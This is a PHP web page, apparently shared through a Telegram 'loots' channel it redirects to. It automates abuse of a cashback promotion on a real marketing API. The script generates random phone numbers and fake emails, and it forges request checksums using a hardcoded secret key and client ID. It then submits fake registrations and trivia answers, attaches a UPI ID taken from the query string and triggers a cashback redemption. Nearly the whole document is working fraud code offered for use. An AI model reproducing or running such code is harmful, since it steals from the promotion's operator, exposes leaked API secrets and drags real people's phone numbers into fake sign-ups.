
<body style='background-color:White'>

   <html><head><title>FREE</title> <meta name="viewport" content="width=device-width"><style>
input[type=text],[type=number], select {
    width: 100%;
    padding: 12px 20px;
    margin: 8px 0;
    display: inline-block;
    border: 1px solid #ccc;
    border-radius: 4px;
    box-sizing: border-box;
}input[type=submit] {
    width: 60%;
    background-color: #4CAF50;
    color: white;
    padding: 14px 20px;
    margin: 8px 0;
    border: none;
    border-radius: 4px;
    cursor: pointer;}input[type=submit]:hover {
    background-color: #45a049;}div {
    border-radius: 5px;
    background-color: #f2f2f2;
    padding: 20px;
}.error {background:#ffebe8; border:1px solid #dd3c10; padding:2px; text-align:center; font-weight:normal; color:maroon;}.success {background:#fff8cc; border:1px solid #ffe222; padding:10px; text-align:center; font-weight:normal; color:#000;}</head>

</style></head><title></title><body><center><b><font color='black' size='3'><hr>10RS Script<center><hr>
<?php
error_reporting(0);
function RandomNumber($length){
$str="";
for($i=0;$i<$length;$i++){
$str.=mt_rand(0,9);
}
return $str;
}

function sha256_hash($data) {
    return hash("sha256", $data);
}

function sort_json_body($json_str) {
    $decoded = json_decode($json_str, true);
    if (!is_array($decoded)) return "";
    krsort($decoded);
    return json_encode($decoded, JSON_UNESCAPED_UNICODE);
}

function generate_checksum($data, $secret_key) {
    $secret_hash = sha256_hash($secret_key);
    $sorted_body = sort_json_body($data);
    $checksum_input = $sorted_body && $sorted_body !== "{}" ? $secret_hash . $sorted_body : $secret_hash;
    return sha256_hash($checksum_input);
}

function generate_mobile() {
    $prefixes = [6, 7, 8, 9];
    $first = $prefixes[array_rand($prefixes)];
    $rest = str_pad(rand(0, 999999999), 9, '0', STR_PAD_LEFT);
    return $first . $rest;
}

function generate_upi($base) {
    return substr($base, 0, 6) . rand(1000, 9999) . "@upi";
}
$secret_key = "*dkaSDs#*k9487ld!*kaSJDsj9784@ADS@197dsk!!dHD@dka267#SD!sk192@";
$client_id = "LKnVCeozqpO9CIsMXW0yzI75iN+4InV3GflzeSNHIuI=";
$number=mt_rand(6666666666,9999999999);

$url='https://web.myfidelity.in/api/v1/parachute_gold/save-user-detail';
$data='{"msisdn":"'.$number.'","firstName":"ASHU","lastName":"","email":"t'.$number.'gcashwala@gmail.com","pinCode":"","consent1":1,"ssoId":"NA"}';
$checksum = generate_checksum($data, $secret_key);
$headers[] = 'Host: web.myfidelity.in';
$headers[] = 'Authorization: Bearer';
$headers[] = 'Msisdn: '.$number.'';
$headers[] = 'Utm-Source: unknown';
$headers[] = 'Appversion: 1.0';
$headers[] = 'Checksum: '.$checksum.'';
$headers[] = 'Appname: Merico_Parachute_Gold';
$headers[] = 'Accept: application/json';
$headers[] = 'Channel: WEB';
$headers[] = 'Content-Type: application/json';
$headers[] = 'Campaignid: 1';
$headers[] = 'Clientid: LKnVCeozqpO9CIsMXW0yzI75iN+4InV3GflzeSNHIuI=';
$headers[] = 'Utm-Medium: unknown';
$headers[] = 'User-Agent: Mozilla/5.0 (Linux; Android 9; ASUS_I005DA Build/PI) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/138.0.7204.179 Mobile Safari/537.36';
$headers[] = 'Utm-Campaign: unknown';
$headers[] = 'Accept-Encoding: gzip, deflate';
$headers[] = 'Accept-Language: en-US,en;q=0.9';
$ch=curl_init();
curl_setopt($ch,CURLOPT_URL,$url);
curl_setopt($ch,CURLOPT_POST,1);
curl_setopt($ch,CURLOPT_POSTFIELDS,$data);
curl_setopt($ch,CURLOPT_RETURNTRANSFER,1);
curl_setopt($ch,CURLOPT_HTTPHEADER,$headers);
curl_setopt($ch,CURLOPT_SSL_VERIFYPEER,false);
curl_setopt($ch,CURLOPT_ENCODING,'gzip, deflate');
$output=curl_exec($ch);
$json=json_decode($output,true);
curl_close($ch);


$url1='https://web.myfidelity.in/api/v1/parachute_gold/save-answers';
$data1='{"msisdn":"8824220516","answersMap":{"trivia1":{"answer":"Once a week","question":"How often do you oil your hair?"},"trivia2":{"answer":"Olive","question":"Which hair oil do you use?"}}}';
$checksum1 = generate_checksum($data1, $secret_key);
$headers1[] = 'Host: web.myfidelity.in';
$headers1[] = 'Authorization: Bearer';
$headers1[] = 'Msisdn: '.$number.'';
$headers1[] = 'Utm-Source: unknown';
$headers1[] = 'Appversion: 1.0';
$headers1[] = 'Checksum: '.$checksum1.'';
$headers1[] = 'Appname: Merico_Parachute_Gold';
$headers1[] = 'Accept: application/json';
$headers1[] = 'Channel: WEB';
$headers1[] = 'Content-Type: application/json';
$headers1[] = 'Campaignid: 1';
$headers1[] = 'Clientid: LKnVCeozqpO9CIsMXW0yzI75iN+4InV3GflzeSNHIuI=';
$headers1[] = 'Utm-Medium: unknown';
$headers1[] = 'User-Agent: Mozilla/5.0 (Linux; Android 9; ASUS_I005DA Build/PI) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/138.0.7204.179 Mobile Safari/537.36';
$headers1[] = 'Utm-Campaign: unknown';
$headers1[] = 'Accept-Encoding: gzip, deflate';
$headers1[] = 'Accept-Language: en-US,en;q=0.9';
$ch1=curl_init();
curl_setopt($ch1,CURLOPT_URL,$url1);
curl_setopt($ch1,CURLOPT_POST,1);
curl_setopt($ch1,CURLOPT_POSTFIELDS,$data1);
curl_setopt($ch1,CURLOPT_RETURNTRANSFER,1);
curl_setopt($ch1,CURLOPT_HTTPHEADER,$headers1);
curl_setopt($ch1,CURLOPT_SSL_VERIFYPEER,false);
curl_setopt($ch1,CURLOPT_ENCODING,'gzip, deflate');
$output1=curl_exec($ch1);
$json1=json_decode($output1,true);
curl_close($ch1);


$upi=$_GET['upi'];
$url2='https://web.myfidelity.in/api/v1/parachute_gold/save-upi-info';
$data2='{"vpa":"'.$upi.'"}';
$checksum2 = generate_checksum($data2, $secret_key);
$headers2[] = 'Host: web.myfidelity.in';
$headers2[] = 'Authorization: Bearer';
$headers2[] = 'Msisdn: '.$number.'';
$headers2[] = 'Utm-Source: unknown';
$headers2[] = 'Appversion: 1.0';
$headers2[] = 'Checksum: '.$checksum2.'';
$headers2[] = 'Appname: Merico_Parachute_Gold';
$headers2[] = 'Accept: application/json';
$headers2[] = 'Channel: WEB';
$headers2[] = 'Content-Type: application/json';
$headers2[] = 'Campaignid: 1';
$headers2[] = 'Clientid: LKnVCeozqpO9CIsMXW0yzI75iN+4InV3GflzeSNHIuI=';
$headers2[] = 'Utm-Medium: unknown';
$headers2[] = 'User-Agent: Mozilla/5.0 (Linux; Android 9; ASUS_I005DA Build/PI) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/138.0.7204.179 Mobile Safari/537.36';
$headers2[] = 'Utm-Campaign: unknown';
$headers2[] = 'Accept-Encoding: gzip, deflate';
$headers2[] = 'Accept-Language: en-US,en;q=0.9';
$ch2=curl_init();
curl_setopt($ch2,CURLOPT_URL,$url2);
curl_setopt($ch2,CURLOPT_POST,1);
curl_setopt($ch2,CURLOPT_POSTFIELDS,$data2);
curl_setopt($ch2,CURLOPT_RETURNTRANSFER,1);
curl_setopt($ch2,CURLOPT_HTTPHEADER,$headers2);
curl_setopt($ch2,CURLOPT_SSL_VERIFYPEER,false);
curl_setopt($ch2,CURLOPT_ENCODING,'gzip, deflate');
$output2=curl_exec($ch2);
$json2=json_decode($output2,true);
curl_close($ch2);

$url3='https://web.myfidelity.in/api/v1/parachute_gold/redemption';
$data3='{"redemptionType":"CASHBACK"}';
$checksum3 = generate_checksum($data3, $secret_key);
$headers3[] = 'Host: web.myfidelity.in';
$headers3[] = 'Authorization: Bearer';
$headers3[] = 'Msisdn: '.$number.'';
$headers3[] = 'Utm-Source: unknown';
$headers3[] = 'Appversion: 1.0';
$headers3[] = 'Checksum: '.$checksum3.'';
$headers3[] = 'Appname: Merico_Parachute_Gold';
$headers3[] = 'Accept: application/json';
$headers3[] = 'Channel: WEB';
$headers3[] = 'Content-Type: application/json';
$headers3[] = 'Campaignid: 1';
$headers3[] = 'Clientid: LKnVCeozqpO9CIsMXW0yzI75iN+4InV3GflzeSNHIuI=';
$headers3[] = 'Utm-Medium: unknown';
$headers3[] = 'User-Agent: Mozilla/5.0 (Linux; Android 9; ASUS_I005DA Build/PI) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/138.0.7204.179 Mobile Safari/537.36';
$headers3[] = 'Utm-Campaign: unknown';
$headers3[] = 'Accept-Encoding: gzip, deflate';
$headers3[] = 'Accept-Language: en-US,en;q=0.9';
$ch3=curl_init();
curl_setopt($ch3,CURLOPT_URL,$url3);
curl_setopt($ch3,CURLOPT_POST,1);
curl_setopt($ch3,CURLOPT_POSTFIELDS,$data3);
curl_setopt($ch3,CURLOPT_RETURNTRANSFER,1);
curl_setopt($ch3,CURLOPT_HTTPHEADER,$headers3);
curl_setopt($ch3,CURLOPT_SSL_VERIFYPEER,false);
curl_setopt($ch3,CURLOPT_ENCODING,'gzip, deflate');
$output3=curl_exec($ch3);
$json3=json_decode($output3,true);
curl_close($ch3);
$status=$json3['status'];
$api_msg=$json3['msg'];
if($status=='SUCCESS'){
    echo"<div class='success'>$api_msg</div>";
}else{
    echo"<div class='error'>$api_msg</div>";
}


?></div></div>
<meta http-equiv='refresh' content='0.01 url=https://telegram.me/mahakloots'>